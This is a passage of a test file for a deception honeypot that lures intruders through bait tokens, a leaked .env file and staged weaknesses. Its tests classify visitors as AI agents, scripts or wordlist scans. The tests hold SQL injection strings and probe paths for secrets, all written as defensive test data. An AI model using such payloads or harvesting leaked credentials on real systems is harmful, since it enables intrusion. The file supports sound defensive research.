  assert.deepEqual(new Origins().lookup('198.51.100.7'), { kind: 'internet' });
});

test('the diagnosis tells an agent, a script and a wordlist apart', async () => {
  const t = new Telemetry({ dir: null, maxLogBytes: 1, origins: await sampleOrigins() });
  const visit = (sid, ip, n, gap, make) => { for (let i = 0; i < n; i++) t.apply({ sid, ip, ts: 1e12 + i * gap(i), ua: 'curl/8', method: 'GET', host: 'api', path: '/', status: 200, bytes: 10, ...make(i) }); };
  const chain = (i) => ({ host: `git-dev-00000${i % 6}`, auth: true, issuer: 'x', canary_action: 'used', canary_valid: true, reveals: [`git-dev-00000${(i + 1) % 6}`], leaks: [`git-dev-00000${(i + 1) % 6}`] });
  visit('aaaaaaaa', '198.51.100.7', 20, () => 9000, chain);
  visit('bbbbbbbb', '198.51.100.8', 20, () => 50, chain);
  visit('cccccccc', '203.0.113.200', 80, () => 20, () => ({ status: 404 }));
  const v = (sid) => t.detail(sid).verdict;
  assert.equal(v('aaaaaaaa'), 'AI agent, or somebody by hand');
  assert.equal(v('bbbbbbbb'), 'Script that follows clues');
  assert.equal(v('cccccccc'), 'Wordlist scan');
  t.apply({ sid: 'dddddddd', ip: '203.0.113.201', ts: 1e12, ua: '', method: 'GET', host: 'git', path: '/explore', status: 200, bytes: 9, auth: true, issuer: 'cccccccc' });
  // A token that travelled from another visitor opens the host, but this one took no bait.
  assert.equal(v('dddddddd'), 'Too little to tell');
  t.apply({ sid: 'dddddddd', ip: '203.0.113.201', ts: 1e12 + 1, ua: '', method: 'GET', host: 'ci', path: '/', status: 200, bytes: 9, auth: true, issuer: 'dddddddd', canary_action: 'used', canary_valid: true });
  assert.equal(v('dddddddd'), 'Took bait');
  // Modelled on the first live run: mostly misses, but with pauses, several clients and varied attacks.
  const kinds = ['SQL injection', 'Path traversal', 'Template injection', 'Login attempt'], uas = ['curl/7.88.1', 'Python-urllib/3.11'];
  const live = (sid, ua) => { for (let i = 0; i < 350; i++) t.apply({ sid, ip: '10.0.0.80', ts: 1e12 + i * 100 + Math.floor(i / 7) * 5000, ua: ua || uas[i % 2], method: 'GET', host: 'www', path: `/x${i}`, status: i % 5 < 3 ? 404 : 200, bytes: 50, techniques: i % 20 ? [] : [kinds[(i / 20) % 4]] }); };
  live('eeeeeeee');
  assert.equal(v('eeeeeeee'), 'AI agent, or somebody by hand');
  live('ffffffff', 'norma/0.4');
  assert.equal(v('ffffffff'), 'Probably Artex');
  const nets = t.overview().networks;
  assert.deepEqual(nets.map((n) => [n.network, n.clients]), [[undefined, 2], ['EXAMPLE-TELECOM', 2], ['EXAMPLE-HOSTING', 2]]);
  // A user agent alone names nobody: anybody can send it.
  for (let i = 0; i < 3; i++) t.apply({ sid: '99999999', ip: '10.0.0.81', ts: 1e12 + i, ua: 'norma/0.4', method: 'GET', host: 'www', path: '/', status: 200, bytes: 5 });
  assert.equal(v('99999999'), 'Too little to tell');
  assert.match(t.detail('99999999').evidence[0], /claims ARTEX/);
});

test('it learns techniques, bait and wanted paths without keeping payloads', async () => {
  const p = await freePort(), d = await mkdtemp(join(tmpdir(), 'traphouse-learn-'));
  const own = await startApp({ ...cfg, port: p, publicPort: p, dataDir: d }, SECRET);
  const ask = (host, path, ip, opt = {}) => request(`http://${host ? `${host}.` : ''}${D}:${p}${path}`, { port: p, ...opt, headers: { ...from(ip), ...opt.headers } });
  for (const ip of ['10.0.5.1', '10.0.5.2']) {
    await ask('', '/tracking?ref=zzpayload%27%20OR%201%3D1--', ip);
    await ask('', '/login', ip, { method: 'POST', body: 'email=x&password=zzsecret%27+UNION+SELECT+1' });
    for (const x of ['/.env', '/wp-admin/7', '/backup.sql', '/phpinfo']) await ask('', x, ip);
    await ask('citrix', '/', ip);
  }
  const git = /deploy:(twk_\w+)@git/.exec((await ask('', '/.git/config', '10.0.5.1')).text)[1];
  await ask('git', '/explore', '10.0.5.2', { headers: bearer(git) });
  const auth = bearer(own.world.cred('api', sidOf('10.0.5.1')));
  for (let i = 1; i < 8; i++) await ask('api', `/v1/documents?owner_id=${i}`, '10.0.5.1', { headers: auth });
  const k = own.telemetry.knowledge.report(), by = (list, n) => list.find((x) => x.name === n);
  assert.equal(by(k.techniques, 'SQL injection').sessions, 2);
  assert.equal(by(k.techniques, 'SQL injection').count, 4);
  assert.equal(by(k.techniques, 'Login attempt').count, 2);
  assert.equal(by(k.techniques, 'ID walking').sessions, 1);
  assert.equal(by(k.wanted, '/wp-admin/N').sessions, 2);
  assert.equal(by(k.wanted, `host citrix.${D}`).count, 2);
  assert.deepEqual([by(k.baits, 'Exposed .git/config').shown, by(k.baits, 'Exposed .git/config').used], [1, 1], 'used from the other address');
  assert.equal(own.telemetry.detail(sidOf('10.0.5.2')).similar[0].ip, '10.0.5.1');
  await own.close();
  assert.doesNotMatch(await readFile(join(d, 'events.jsonl'), 'utf8'), /zzpayload|zzsecret/);
  const again = await startApp({ ...cfg, port: p, publicPort: p, dataDir: d }, SECRET);
  assert.deepEqual(again.telemetry.knowledge.report(), k);
  await again.close();
});

test('ordinary browsing is not taken for an attack', async () => {
  const ip = '10.0.6.1';
  for (const x of ['/', '/services', '/news?page=2', '/news/3', '/tracking?ref=TW184220', '/developers', '/assets/app.js']) await get('', x, from(ip));
  assert.deepEqual(app.telemetry.detail(sidOf(ip)).techniques, []);
});

test('hunts change theme on the way and never hand out a full number', async () => {
  const seen = new Set();
  for await (const s of hunt({ domain: D, port, maxRequests: 900, headers: from('10.0.7.1') })) if (s.label.includes('-')) seen.add(app.world.theme(s.label));
  const d = app.telemetry.detail(sidOf('10.0.7.1'));
  assert.ok(seen.size >= 3, [...seen].join());
  assert.ok(d.switches >= 3 && d.switches < d.visited, `${d.switches} switches on ${d.visited} hosts`);
  for (const key of ['cards', 'crypto', 'payroll', 'signing', 'customers']) {
    const label = app.world.childAs('api', 'vault', key, 'theme-test'), auth = { ...from('10.0.7.2'), ...bearer(app.world.cred(label, sidOf('10.0.7.2'))) };
    assert.equal(app.world.theme(label), key);
    const root = JSON.parse((await get(label, '/')).text).resources[0];
    assert.equal((await get(label, root)).status, 401);
    const rows = await get(label, root, auth), one = await get(label, `${root}/7`, auth);
    assert.equal(JSON.parse(rows.text).items.length, 20);
    assert.equal(one.status, 200);
    const plain = (rows.text + one.text).replace(/"(salt|iv|ciphertext|tag|fingerprint)": "[^"]*"/g, '');
    assert.doesNotMatch(plain, /\b\d(?:[ -]?\d){12,18}\b|\b(bc1q[0-9a-z]{20,}|0x[0-9a-f]{40})\b|\b[A-Z]{2}\d{2}[A-Z0-9]{11,}\b/, key);
  }
});

test('key shares lead on and then turn to another theme', async () => {
  const w = app.world, ip = '10.0.7.3';
  let label = w.childAs('api', 'vault', 'crypto', 'shares'), headers = (l) => ({ ...from(ip), ...bearer(w.cred(l, sidOf(ip))) }), body;
  for (let n = 1; n <= 4; n++) { const r = JSON.parse((await get(label, `/v1/wallets/${n}/reveal`, headers(label))).text); if (r.held_by) body = r; }
  let url = new URL(body.held_by), token = body.token;
  for (let hop = 0; hop < 4; hop++) {
    assert.equal(w.theme(url.hostname.split('.')[0]), 'crypto');
    const res = await request(url.href, { port, headers: { ...from(ip), ...bearer(token) } });
    assert.equal(res.status, 200, url.href);
    body = JSON.parse(res.text);
    if (hop < 3) { url = new URL(body.current.url); token = body.current.token; }
  }
  const last = new URL(body.handover.url).hostname.split('.')[0];
  assert.notEqual(w.theme(last), 'crypto');
  assert.equal(w.checkCred(last, body.handover.token), sidOf(ip));
});

test('inner pages have their stylesheet, and build logs are no admin attempt', async () => {
  const label = hostOf('ci'), ip = '10.0.8.1', auth = { ...from(ip), ...bearer(app.world.cred(label, sidOf(ip))) };
  assert.equal((await get(label, '/assets/site.css', from(ip))).status, 200);
  const job = JSON.parse((await get(label, '/api/json', auth)).text).jobs[0];
  assert.equal((await get(label, `/job/${job.name}/${job.lastBuild}/consoleText`, auth)).status, 200);
  assert.deepEqual(app.telemetry.detail(sidOf(ip)).techniques, []);
});

test('the website has bait where agents look, and stays quiet elsewhere', async () => {
  const h = from('10.0.9.1');
  const map = await get('', '/sitemap.xml', h);
  for (const m of map.text.matchAll(/<loc>([^<]+)/g)) assert.equal((await request(m[1], { port, headers: h })).status, 200, m[1]);
  for (const p of ['/api', '/openapi.json']) { const r = await get('', p, h); assert.equal(r.status, 302); assert.equal((await request(r.headers.location, { port, headers: h })).status, 200); }
  for (const [p, theme] of [['/wallets', 'crypto'], ['/payouts', 'cards'], ['/hr', 'payroll'], ['/releases', 'signing'], ['/crm', 'customers']]) {
    const src = /<script src="([^"]+config\.js)"/.exec((await get('', p, h)).text)[1];
    const js = (await get('', src, h)).text, url = /endpoint:"([^"]+)"/.exec(js)[1], token = /Bearer (twk_\w+)/.exec(js)[1];
    assert.equal(app.world.theme(new URL(url).hostname.split('.')[0]), theme);
    assert.equal((await request(url, { port, headers: { ...h, ...bearer(token) } })).status, 200);
  }
  for (const p of ['/kyc', '/aml', '/constructor', '/wallets/x', '/toString/config.js']) assert.equal((await get('', p, h)).status, 404, p);
});

test('a guest reaches a first token at once and can open every host it finds', async () => {
  for (let i = 1; i < 30; i++) {
    const ip = `10.0.10.${i}`, auth = { ...from(ip), ...bearer(app.world.cred('api', sidOf(ip))) };
    const own = JSON.parse((await get('api', '/v1/documents', auth)).text);
    assert.equal(own.owner_id, JSON.parse((await get('api', '/v1/me', auth)).text).id);
    assert.match((await get('api', `/v1/documents/${own.items[0].id}`, auth)).text, /twk_/);
  }
  const ip = '10.0.10.99', auth = { ...from(ip), ...bearer(app.world.cred('api', sidOf(ip))) };
  for (const role of ['git', 'ci', 'store', 'metrics', 'config', 'vault', 'api', ...WIDE_ROLES]) for (const label of [WIDE_ROLES.includes(role) ? wideOf(role) : hostOf(role), ...(['api', 'vault'].includes(role) ? [] : [{ net: 'netbox', idp: 'sso' }[role] || role])]) {
    const path = { git: '/explore', ci: '/api/json', store: '/', metrics: '/api/search', config: '/v1/kv/', vault: '/v1/audit', api: '/v1/me', net: '/api/sites', idp: '/api/users', mail: '/api/mailboxes', pay: '/v1/accounts', vpn: '/api/profiles', db: '/api/databases' }[role];
    const locked = await get(label, path, from(ip)), where = /http[^"<\s]+\/svc-[a-z0-9-]+/.exec(locked.text)[0];
    const doc = await request(where, { port, headers: auth });
    assert.equal(doc.status, 200, where);
    assert.equal((await get(label, path, { ...from(ip), ...bearer(/twk_\w+/.exec(doc.text)[0]) })).status, 200, label);
  }
  for (const bad of ['www', 'api', 'git-stg-000000', 'jenkins']) assert.equal((await get('api', `/v1/documents/svc-${bad}`, auth)).status, 404, bad);
});

test('a new run counts from zero, can split at an earlier moment, and keeps the log', async () => {
  const p = await freePort(), d = await mkdtemp(join(tmpdir(), 'traphouse-runs-')), conf = { ...cfg, port: p, publicPort: p, dataDir: d };
  let own = await startApp(conf, SECRET);
  const ev = (ts, over = {}) => own.telemetry.record({ ts, sid: 'aaaaaaaa', ip: '10.0.0.80', ua: 'norma/0.4', method: 'GET', host: 'git-dev-000001', path: '/', status: 200, bytes: 40, theme: 'crypto', ...over });
  const t0 = Date.now() - 3600e3;
  ev(t0, { host: 'api', theme: undefined, reveals: ['git-dev-000001'] });
  for (let i = 1; i < 10; i++) ev(t0 + i * 1000);
  const back = t0 + 600e3;
  for (let i = 0; i < 5; i++) ev(back + i * 1000);
  assert.deepEqual(own.telemetry.overview().pauses.map((x) => x.from), [back]);
  const post = (body) => request(`http://localhost:${own.dashPort}/api/runs`, { port: own.dashPort, method: 'POST', headers: { cookie: own.access.login(own.access.issue()), origin: `http://localhost:${own.dashPort}`, 'content-type': 'application/json' }, body: JSON.stringify(body) });
  const made = JSON.parse((await post({ from: back, name: 'Second task' })).text);
  const count = (run) => own.telemetry.overview(run).totals.requests;
  assert.deepEqual([count('first'), count(made.id), count('all')], [10, 5, 15]);
  assert.equal(own.telemetry.detail('aaaaaaaa', made.id).depth, 1, 'the place in the maze is kept');
  assert.equal((await post({ from: Date.now() + 1e6 })).status, 409);
  assert.equal((await post({ from: back })).status, 409);
  const now = JSON.parse((await post({})).text);
  assert.equal(count(now.id), 0);
  const shown = JSON.parse((await request(`http://localhost:${own.dashPort}/api/overview`, { port: own.dashPort, headers: { cookie: own.access.login(own.access.issue()) } })).text);
  assert.deepEqual([shown.totals.requests, shown.runs.length], [0, 3], 'the page opens on the newest run');
  ev(Date.now());
  assert.deepEqual([count('first'), count(made.id), count(now.id), count('all')], [10, 5, 1, 16]);
  await own.telemetry.writing;
  const log = await readFile(join(d, 'events.jsonl'), 'utf8');
  assert.equal(log.trim().split('\n').length, 19, '16 requests, 2 run marks and a start note');
  await own.close();
  own = await startApp(conf, SECRET);
  assert.deepEqual([count('first'), count(made.id), count(now.id), count('all')], [10, 5, 1, 16]);
  assert.deepEqual(own.telemetry.runs.map((x) => x.name), ['Run 1', 'Second task', 'Run 3']);
  await own.close();
});

test('requests that arrive during a split are not lost', async () => {
  const d = await mkdtemp(join(tmpdir(), 'traphouse-split-')), t = new Telemetry({ dir: d, maxLogBytes: 1e8, origins: new Origins() });
  await t.load();
  const t0 = Date.now() - 600e3, ev = (i) => t.record({ ts: t0 + i, sid: 'aaaaaaaa', ip: '10.0.0.1', ua: 'curl', method: 'GET', host: 'www', path: '/', status: 200, bytes: 1 });
  for (let i = 0; i < 3000; i++) ev(i);
  let n = 3000;
  const timer = setInterval(() => ev(n++), 0);
  await t.startRun({ from: t0 + 1000 });
  for (let i = 0; i < 20; i++) ev(n++);
  clearInterval(timer);
  assert.ok(n > 3020);
  assert.deepEqual([t.overview('first').totals.requests, t.overview('all').totals.requests], [1000, n]);
});

const wideOf = (role) => app.world.makeLabel(role, 'gdn', '0a1');
const sign = (label, ip) => ({ ...from(ip), ...bearer(app.world.cred(label, sidOf(ip))) });

test('the inventory lists a large network in which every host exists', async () => {
  const auth = sign('netbox', '10.0.11.1'), seen = new Set();
  const read = async (p) => JSON.parse((await get('netbox', p, auth)).text);
  const first = await read('/api/devices');
  assert.ok(first.total > 40000);
  assert.equal(first.total, NET_ROLES.length * SITES.length * 168);
  for (const p of ['/api/devices', '/api/devices?page=700', '/api/devices?role=db&site=ham', '/api/devices?role=db&site=ham&page=7', `/api/devices?page=${Math.ceil(first.total / 25)}`]) {
    const list = await read(p);
    assert.ok(list.items.length, p);
    for (const d of list.items) {
      const host = app.world.resolve(d.name);
      assert.ok(host && !host.entry, d.name);
      if (p.includes('role=db')) assert.match(d.name, /^db-ham-/);
      assert.equal((await read(d.href)).name, d.name);
      seen.add(d.name);
    }
  }
  assert.ok(seen.size > 100);
  const all = new Set();
  for (let p = 1; p <= 7; p++) for (const d of (await read(`/api/devices?role=pay&site=osl&page=${p}`)).items) all.add(d.name);
  assert.equal(all.size, 168, 'no host twice');
  const ip = /\b(?:10|192\.168|172\.(?:1[6-9]|2\d|3[01]))\.\d+\.\d+(?:\.\d+)?\b/;
  assert.doesNotMatch(JSON.stringify(first) + JSON.stringify(await read('/api/segments')), ip);
});

test('the rich targets repeat exactly, stay in the domain and complete nothing', async () => {
  const start = { net: '/api/devices', idp: '/api/service-accounts', mail: '/api/mailboxes', pay: '/v1/payouts', vpn: '/api/profiles', db: '/api/databases' };
  for (const role of WIDE_ROLES) {
    const label = wideOf(role), auth = sign(label, '10.0.11.2'), queue = ['/', start[role], '/api/users', '/api/groups', '/api/search?q=password', '/api/segments', '/v1/accounts', '/nope'], seen = new Set(queue);
    let tokens = 0, ok = 0;
    for (let i = 0; i < 70 && queue.length; i++) {
      const p = queue.shift(), a = await get(label, p, auth), b = await get(label, p, auth), strip = (r) => r.text.replace(/[0-9a-f]{8}-[0-9a-f]{4}-[0-9a-f]{4}-[0-9a-f]{4}-[0-9a-f]{12}/g, '');
      assert.equal(strip(a), strip(b), `${label}${p} changed`);
      assert.ok(a.status < 500, p);
      assert.doesNotMatch(a.text, /undefined|NaN|\[object/, p);
      if (a.status === 200) ok++;
      for (const m of a.text.matchAll(/https?:\/\/([a-z0-9.-]+)/g)) assert.ok(m[1] === D || m[1].endsWith(`.${D}`), m[1]);
      for (const m of a.text.matchAll(/([a-z]+-[a-z0-9]+-[0-9a-f]{6})\.tarnwick/g)) assert.ok(app.world.resolve(`${m[1]}.${D}`), `${m[1]} does not exist`);
      // The request ID is random, and now and then it looks like a card number.
      const plain = strip(a).replace(/"(salt|iv|ciphertext|tag|session_hash|vault_token|hash|secret)": "[^"]*"/g, '');
      assert.doesNotMatch(plain, /\b\d(?:[ -]?\d){12,18}\b|\b[A-Z]{2}\d{2}[A-Z0-9]{11,}\b/, p);
      tokens += (a.text.match(/twk_[0-9a-f]{36}/g) || []).length;
      for (const m of a.text.matchAll(/"(?:href|next|approve|thread)": "(\/[^"]+)"/g)) if (!seen.has(m[1])) { seen.add(m[1]); queue.push(m[1]); }
    }
    assert.ok(ok > 30 && tokens > 0, `${role}: ${ok} pages, ${tokens} tokens`);
  }
});

test('mail can be searched, and hits belong to the subject', async () => {
  const auth = sign('mail', '10.0.11.3'), hits = JSON.parse((await get('mail', '/api/search?q=Wallet', auth)).text);
  assert.ok(hits.total > 1000 && hits.items.length === 20);
  for (const h of hits.items) { const m = JSON.parse((await get('mail', h.href, auth)).text); assert.equal(m.subject, h.subject); assert.match(m.subject, /wallet|share/i); assert.ok(m.body.length > 500); }
  assert.equal(JSON.parse((await get('mail', '/api/search?q=%3Cb%3E', auth)).text).total, 0);
});

test('a hunter that starts in the new part does not run dry either', async () => {
  const ip = '10.0.11.4', roles = new Set(); let last, steps = 0;
  for await (const s of hunt({ domain: D, port, maxRequests: 700, headers: from(ip), start: { label: 'netbox', token: app.world.cred('netbox', sidOf(ip)) } })) { assert.ok(s.ok, s.label); roles.add(s.role); last = s; steps++; }
  assert.ok(last.next && steps > 25, `${steps} steps, ended at ${last.label}`);
  assert.ok(roles.size >= 9, [...roles].join());
  assert.ok(app.telemetry.detail(sidOf(ip)).depth > 20);
});

test('the intranet and the guessed names open the new part', async () => {
  const h = from('10.0.11.5'), page = (await get('', '/intranet', h)).text;
  for (const l of ['netbox', 'sso', 'mail', 'pay', 'vpn', 'db']) { assert.match(page, new RegExp(`http://${l}\\.`)); assert.equal((await get(l, '/', h)).status, 200, l); }
  assert.equal((await get('', '/admin', h)).status, 302);
});

test('a visitor that is shown thousands of hosts is still followed', async () => {
  const t = new Telemetry({ dir: null, maxLogBytes: 1, origins: new Origins() }), base = { sid: 'aaaaaaaa', ip: '10.0.0.1', ua: '', method: 'GET', path: '/', status: 200, bytes: 1 };
  const name = (i) => `db-gdn-${String(i).padStart(6, '0')}`;
  for (let i = 0; i < 200; i++) t.apply({ ...base, ts: 1e12 + i, host: 'netbox', reveals: Array.from({ length: 25 }, (_, k) => name(i * 25 + k)) });
  t.apply({ ...base, ts: 2e12, host: name(4999) });
  assert.deepEqual([t.detail('aaaaaaaa').depth, t.detail('aaaaaaaa').hosts.at(-1).from], [1, 'netbox']);
});

test('company name and token prefix are settings', async () => {
  const p = await freePort(), own = await startApp(loadConfig({ TRAP_PORT: String(p), DASH_PORT: '0', TRAP_DATA_DIR: dir, TRAP_DELAY_MS: '0', TRAP_RATE: '10000', TRAP_BURST: '100000', TRAP_DOMAIN: 'nordkai.localhost', TRAP_COMPANY: 'Nordkai <Lines>', TRAP_TOKEN_PREFIX: 'nk' }), SECRET, { persist: false });
  try {
    const home = await request(`http://nordkai.localhost:${p}/`, { port: p });
    assert.match(home.text, /Nordkai &(lt|#60);Lines/);
    assert.match(home.headers['set-cookie'][0], /^nk_sid=/);
    const token = JSON.parse((await request(`http://api.nordkai.localhost:${p}/v1/auth/guest`, { port: p, method: 'POST' })).text).access_token;
    assert.match(token, /^nk_/);
    const basic = await request(`http://api.nordkai.localhost:${p}/v1/me`, { port: p, headers: { authorization: `Basic ${Buffer.from(`svc:${token}`).toString('base64')}` } });
    assert.equal(basic.status, 200);
    let steps = 0, text = home.text;
    for await (const s of hunt({ domain: 'nordkai.localhost', port: p, tokenPrefix: 'nk', maxRequests: 200 })) { assert.ok(s.ok); steps++; }
    assert.ok(steps > 5);
    for (const [l, path] of [['', '/developers'], ['store', '/'], ['netbox', '/'], ['api', '/openapi.json'], ['api', '/docs']]) text += (await request(`http://${l ? `${l}.` : ''}nordkai.localhost:${p}${path}`, { port: p, headers: { authorization: `Bearer ${own.world.cred(l || 'www', own.world.hex(8, 'sid', '127.0.0.1'))}` } })).text;
    assert.doesNotMatch(text, /tarnwick|twk_|\btw-/i);
  } finally { await own.close(); }
  for (const bad of ['TW', 'a', 'shr', 'x.*']) assert.throws(() => loadConfig({ TRAP_TOKEN_PREFIX: bad }), /TRAP_TOKEN_PREFIX/);
});

const FLAW_PATHS = { security: '/.well-known/security.txt', version: '/version', health: '/health', listing: '/assets/', library: '/assets/vendor/jquery-1.12.4.min.js', sourcemap: '/assets/app.js.map', trace: '/debug', changelog: '/changelog', package: '/package.json', status: '/nginx_status', accounts: '/account/check?email=x', invoices: '/invoices/48213', graphql: '/graphql?query=%7B__schema%7Btypes%7Bname%7D%7D%7D', metrics: '/metrics', logs: '/logs/', backup: '/backup/', env: '/.env', repo: '/.git/config', script: '/wallets/config.js', actuator: '/actuator/env', info: '/info', ignore: '/.gitignore', npmrc: '/.npmrc', leftover: '/test', dockerfile: '/Dockerfile', compose: '/docker-compose.yml', cors: '/' };

test('weaknesses come in every tier, many small and few serious', async () => {
  assert.deepEqual(Object.keys(FLAW_PATHS).sort(), FLAWS.map((f) => f.key).sort());
  const h = from('10.0.12.1'), tiers = { high: 0, medium: 0, low: 0, info: 0 }, found = new Set();
  const labels = Array.from({ length: 60 }, (_, i) => (i % 2 ? app.world.childWide('netbox', 'flaws', i) : app.world.child('api', 'flaws', i))).filter((l) => !/^(store|vault)-/.test(l));
  for (const label of labels) for (const f of FLAWS.filter((x) => !x.built)) {
    const p = FLAW_PATHS[f.key], auth = { ...h, ...bearer(app.world.cred(label, sidOf('10.0.12.1'))) }, r = await get(label, p, auth);
    assert.ok(r.status < 500 || f.key === 'trace', `${label}${p}`);
    assert.doesNotMatch(r.text, /undefined \(?!reading|NaN|\[object/, p);
    if (flawOf({ host: label, path: p.split('?')[0], status: r.status })) { tiers[f.tier]++; found.add(f.key); assert.equal((await get(label, p, auth)).text, r.text, p); }
  }
  assert.ok(tiers.info + tiers.low > 3 * tiers.medium && tiers.medium > 2 * tiers.high, JSON.stringify(tiers));
  for (const f of FLAWS.filter((x) => x.odds >= 0.1 && !x.built)) assert.ok(found.has(f.key), `${f.key} on no host`);
  for (const f of FLAWS.filter((x) => x.site || x.built?.includes('www'))) {
    const r = await get('', FLAW_PATHS[f.key], h);
    assert.equal(flawOf({ host: 'www', path: FLAW_PATHS[f.key].split('?')[0], status: r.status })?.key, f.key, f.key);
  }
  const learned = app.telemetry.overview('all').learned.flaws;
  assert.equal(learned.length, FLAWS.length);
  assert.deepEqual(learned.map((f) => TIERS.indexOf(f.tier)), learned.map((f) => TIERS.indexOf(f.tier)).sort());
  assert.ok(learned.find((f) => f.name === 'Invoices readable by number').count > 0);
});

test('weaknesses answer sensibly and give nothing dangerous away', async () => {
  const h = from('10.0.12.2'), read = async (p) => get('', p, h), mail = app.world.person(77).email;
  assert.equal(JSON.parse((await read(`/account/check?email=${encodeURIComponent(mail)}`)).text).exists, true);
  assert.equal(JSON.parse((await read(`/account/check?email=x${encodeURIComponent(mail)}`)).text).exists, false);
  const a = (await read('/invoices/48213')).text;
  assert.notEqual(a, (await read('/invoices/48214')).text);
  assert.doesNotMatch(a, /\b\d(?:[ -]?\d){12,18}\b|\b[A-Z]{2}\d{2}[A-Z0-9]{11,}\b/);
  for (const p of ['/invoices/39999', '/invoices/98000', '/invoices/048213', '/.env.bak', '/.env.local', '/.git/index', '/backup/', '/metrics']) assert.equal((await read(p)).status, 404, p);
  assert.equal((await read('/assets')).headers.location, '/assets/');
  assert.equal((await read('/graphql')).status, 400);
  for (const m of (await read('/assets/')).text.matchAll(/href="([^"]+)"/g)) assert.equal((await read(`/assets/${m[1]}`)).status, 200, m[1]);
  // The account check is there for whoever finds it; the register page asks for nothing.
  const register = (await read('/register')).text;
  assert.equal(register.match(/<main>/g).length, 1); assert.match(register, /<footer class="site">/); assert.match(register, /class="crumbs"/);
  assert.doesNotMatch(register, /<form|<input|account\/check/);
  // The odds are low, so look for a host that has the file, and try its token.
  for (let i = 0; ; i++) {
    const l = app.world.childWide('netbox', 'env', i), r = await get(l, '/.env', h);
    if (r.status !== 200) continue;
    const [, host] = /UPSTREAM_URL=http:\/\/([^.]+)\./.exec(r.text), [, token] = /UPSTREAM_TOKEN=(\S+)/.exec(r.text);
    assert.equal(app.world.checkCred(host, token), sidOf('10.0.12.2'));
    await get(host, '/', { ...h, ...bearer(token) });
    assert.equal(app.telemetry.detail(sidOf('10.0.12.2')).hosts.find((x) => x.label === host).leak.source, 'Environment file');
    break;
  }
});

test('the public website neither sends a visitor on nor takes their details', async () => {
  const h = from('10.0.12.6'), home = (await get('', '/', h)).text, [, src] = /<script src="([^"]+)"/.exec(home);
  // The script is versioned by its contents, is the one the page names, and asks no other host by itself.
  assert.match(src, /^\/assets\/app\.js\?v=[0-9a-f]{6}$/);
  const js = await get('', src, h);
  assert.equal(js.status, 200); assert.match(js.headers['cache-control'], /max-age/);
  assert.doesNotMatch(js.text, /fetch\(|XMLHttpRequest|sendBeacon|new Image/);
  assert.equal(js.text, (await get('', '/assets/app.js', h)).text);
  // A sign-in form that cannot send anything: no field has a name, and all are disabled.
  for (const method of ['GET', 'POST']) {
    const r = await get('', '/login', h, method === 'POST' ? { method, body: 'email=a%40b.c&password=x' } : {}), form = /<form[\s\S]*?<\/form>/.exec(r.text)[0];
    assert.equal(r.status, method === 'POST' ? 401 : 200);
    assert.doesNotMatch(form, /\sname=|type="submit"|<button(?![^>]*type="button")/);
    assert.match(form, /<fieldset disabled/);
  }
});

test('the partner API document matches what the API answers', async () => {
  const h = from('10.0.12.7'), doc = JSON.parse((await get('api', '/openapi.json', h)).text);
  for (const [path, ops] of Object.entries(doc.paths)) for (const [method, op] of Object.entries(ops)) {
    for (const p of op.parameters ?? []) assert.ok(p.schema && ['path', 'query'].includes(p.in) && (p.in !== 'path' || p.required), `${method} ${path} ${p.name}`);
    const named = [...path.matchAll(/\{(\w+)\}/g)].map((m) => m[1]);
    assert.deepEqual((op.parameters ?? []).filter((p) => p.in === 'path').map((p) => p.name), named, `${method} ${path}`);
    assert.ok(Object.keys(op.responses).length, `${method} ${path}`);
  }
  const codes = (path, method) => Object.keys(doc.paths[path][method].responses).map(Number);
  // What the API really says is among what the document says it says.
  const guest = JSON.parse((await get('api', '/v1/auth/guest', h, { method: 'GET' })).text).access_token;
  for (const [path, method, opt] of [['/v1/auth/guest', 'get'], ['/v1/auth/guest', 'post'], ['/v1/access-requests', 'post', { body: 'requester=a&purpose=b', headers: { 'content-type': 'application/x-www-form-urlencoded' } }], ['/v1/access-requests', 'post', { body: 'requester=a' }], ['/v1/me', 'get'], ['/v1/shipments/1', 'get', {}, '/v1/shipments/{id}']]) {
    const r = await get('api', path, { ...h, ...bearer(guest), ...opt?.headers }, { method: method.toUpperCase(), ...(opt?.body ? { body: opt.body } : {}) });
    const doc_path = path.startsWith('/v1/shipments/') ? '/v1/shipments/{id}' : path;
    assert.ok(codes(doc_path, method).includes(r.status), `${method} ${path} ${r.status}`);
  }
  assert.ok(codes('/v1/me', 'get').includes((await get('api', '/v1/me', h)).status));
  // Every record the total counts is on some page.
  const first = JSON.parse((await get('api', '/v1/shipments', { ...h, ...bearer(guest) })).text), pages = Math.ceil(first.total / 15);
  const last = JSON.parse((await get('api', `/v1/shipments?page=${pages}`, { ...h, ...bearer(guest) })).text);
  assert.equal(last.page, pages); assert.equal(last.next, null); assert.equal(last.items.at(-1).id, 100000);
  assert.equal(JSON.parse((await get('api', `/v1/shipments?page=${pages - 1}`, { ...h, ...bearer(guest) })).text).next, `/v1/shipments?page=${pages}`);
});

test('a person has one number everywhere', async () => {
  const h = from('10.0.12.8'), as = (l) => ({ ...h, ...bearer(app.world.cred(l, sidOf('10.0.12.8'))) });
  for (const id of [1, 17, 402]) {
    const dir = JSON.parse((await get('sso', `/api/users/${id}`, as('sso'))).text), api = JSON.parse((await get('api', `/v1/users/${id}`, as('api'))).text);
    assert.deepEqual([api.name, api.login, api.email], [dir.name, dir.login, dir.email], `user ${id}`);
    assert.equal(JSON.parse((await get('', `/account/check?email=${encodeURIComponent(api.email)}`, h)).text).exists, true);
  }
});

test('the website leaks an environment file and looks like a repository', async () => {
  const h = from('10.0.12.4'), sid = sidOf('10.0.12.4'), env = (await get('', '/.env', h)).text;
  const [, host] = /UPSTREAM_URL=http:\/\/([^.]+)\./.exec(env), [, token] = /UPSTREAM_TOKEN=(\S+)/.exec(env);
  assert.equal(app.world.checkCred(host, token), sid);
  assert.equal((await request(`http://127.0.0.1:${port}/.env`, { port, headers: { ...h, host: '203.0.113.9' } })).text, env, 'by address as well');
  assert.notEqual((await get(host, '/', { ...h, ...bearer(token) })).status, 401);
  assert.equal(app.telemetry.detail(sid).hosts.find((x) => x.label === host).leak.source, 'Environment file');
  const branch = /^ref: refs\/heads\/(\w+)\n$/.exec((await get('', '/.git/HEAD', h)).text)[1];
  assert.match((await get('', '/.git/config', h)).text, new RegExp(`\\[branch "${branch}"\\]`));
  assert.equal((await get(hostOf('api'), '/.git/HEAD', h)).status, 404);
});

test('a guest token comes with GET as well as POST', async () => {
  const h = from('10.0.12.5'), ask = (method, host = 'api') => get(host, '/v1/auth/guest', h, { method });
  const a = await ask('GET'), b = await ask('POST'), token = JSON.parse(a.text).access_token;
  assert.deepEqual([a.status, b.status], [200, 200]);
  assert.equal(token, JSON.parse(b.text).access_token);
